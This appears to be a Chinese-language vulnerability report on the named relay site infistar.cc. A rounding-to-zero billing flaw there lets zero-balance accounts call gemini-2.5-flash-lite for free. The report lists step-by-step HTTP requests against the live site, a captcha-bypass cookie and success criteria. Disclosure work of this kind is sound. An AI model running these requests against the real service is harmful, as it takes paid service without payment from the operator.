# infistar.cc relay 计费取整失效：零/负余额免费产出 gemini-2.5-flash-lite

## 一、结论
New API 定制分支的 `tiered_expr` 计费把「模型倍率 × token 用量」算成浮点配额后按整数入账。
`gemini-2.5-flash-lite` 这类极低价模型单次调用计算值 < 1 配额，被截断（向下取整）为 0。
结果：余额 0 甚至为负的普通 `role=1` 用户，仍可用自助签发的 `sk-` 令牌反复调用该模型拿到真实文本，
余额不再下降、`used_quota` 也不再累加。

影响边界：只能免费产出文本，**不能增加余额、不能提现、不能换额度**。
对预扣非零配额的模型/图像模型依然被 `insufficient_user_quota` 拦截，
所以这**不是普遍性余额校验绕过**，而是计费精度缺陷（免费额度滥用）。定级 low。

## 二、前置条件
1. 一个自有 `role=1` 普通账号，余额 0（无需充值）。
2. 登录面可能被站点专用 captcha 挡住（infistar 为 `infistar_captcha_pass` cookie 旁路，
   或走正常验证码登录）——拿到 `data.access_token` 即可。
3. 站点提供自助签发令牌的接口（本例 `POST /api/infinite-canvas/bootstrap`，
   签出的 sk- 令牌 `unlimited_quota=true`、`group=图片视频生成`）。
4. `curl` 必须 `--noproxy '*'` 直连目标；经本机/平台 MITM 代理会被改写，结论不可信。

## 三、复现步骤

### 0) 登录（取 dashboard access JWT）
```http
POST https://infistar.cc/api/user/login
Content-Type: application/json

{"username":"<role=1 账号>","password":"<REDACTED>"}
```
响应示例：
```json
{"data":{"access_token":"eyJ...","id":126548,"role":1,"group":"default"}}
```

### 1) 自助签发本人 sk- 令牌
```http
POST https://infistar.cc/api/infinite-canvas/bootstrap
Authorization: Bearer <ACCESS_TOKEN>
Content-Type: application/json

{}
```
响应示例：
```json
{"data":{"api_key":"sk-<REDACTED>","target_origin":"https://canvas.infistar.cc","models":[/* 179 项 */]}}
```

### 2) 余额基线
```http
GET https://infistar.cc/api/user/self
Authorization: Bearer <ACCESS_TOKEN>
```
```json
{"data":{"id":126548,"role":1,"group":"default","quota":0,"used_quota":0}}
```

### 3) 零余额下调用极低价模型（连打 3 次）
```http
POST https://infistar.cc/v1/chat/completions
Authorization: Bearer sk-<REDACTED>
Content-Type: application/json

{"model":"gemini-2.5-flash-lite","messages":[{"role":"user","content":"hi"}],"max_tokens":1,"stream":false}
```
- 第 1 次：HTTP 200，返回 `choices[0].message.content` 真实文本；
  同时余额 0 → **-1**、`used_quota` 0 → 1（说明这一次按 1 配额结算）。
- 第 2、3 次：仍 HTTP 200 有正文；此后 `GET /api/user/self` 的 `quota` 恒 **-1**、
  `used_quota` 恒 **1** —— 不再扣费，但服务照给。

### 4) 计费流水：证明确实是「<1 配额被取整为 0」
```http
GET https://infistar.cc/api/log/self?p=0&page_size=10
Authorization: Bearer <ACCESS_TOKEN>
```
```json
[{"token_id":35029,"model_name":"gemini-2.5-flash-lite","quota":0,
  "other":"{\"billing_mode\":\"tiered_expr\",\"group_ratio\":1,\"matched_tier\":\"fx\",\"model_ratio\":0,\"supply_group\":\"gemini-proxy\",\"user_group_ratio\":-1}"}]
```
关键字段：`billing_mode=tiered_expr` + `quota=0` + `model_ratio=0`。

### 5) 阴性对照（必做，排除「余额校验整体放行」）
用**同一把** sk- 令牌打计费非零的模型：
```json
{"model":"gemini-3.1-flash-lite" | "doubao-seed-2-0-mini-260428" | ...}
POST /v1/images/generations {"model":"gpt-image-2","prompt":"...","n":1,"size":"1024x1024"}
POST /v1/images/generations {"model":"grok-imagine-image",...}
```
四个全部返回：
```json
HTTP 403 {"error":{"message":"Balance is in arrears by ¥0.00, and no deduction was made this time...","code":"insufficient_user_quota"}}
```
→ 说明闸门本身正常，只有「计费值为 0」的模型能穿过去。

## 四、判据
- **成立**：`/api/log/self` 记 `quota=0`（或 `model_ratio=0`），而响应 200 且含真实生成内容；
  再重复调用，`quota`/`used_quota` 不再变化。
- **不成立**：返回 403 `insufficient_user_quota`（该模型计费 ≥1 配额）、
  或 `quota` 记录非 0（站点已做向上取整/最小计费修补）、或 503 `model_not_found`（渠道没接）。

## 五、常见失败原因
1. 403 `insufficient_user_quota`：换更便宜的模型；该模型本就要 ≥1 配额，天然挡住。
2. 503 `model_not_found` / 无可用渠道：中转侧没配该模型，与计费无关。
3. 响应是代理页 / 空 body：本机代理没加 `--noproxy '*'`。
4. 计费流水 `quota` 非 0：`tiered_expr` 表达式取值 ≥1，或站点已在 `PostConsumeQuota` 里做了
   `max(1, ...)` 之类的最小计费修补。

## 六、与相邻条目的区别
- 同站 `infistar.cc` 的 `infistar_captcha_pass` 旁路 + 登录限速条目讲的是**登录面**，与计费无关。
- New API 系 `relay /v1` 接受 dashboard JWT / 令牌级控制失效条目讲的是**鉴权面**。
- 本条只讲**计费面**：低价模型计算结果被整数截断为 0，导致零/负余额免费产出。
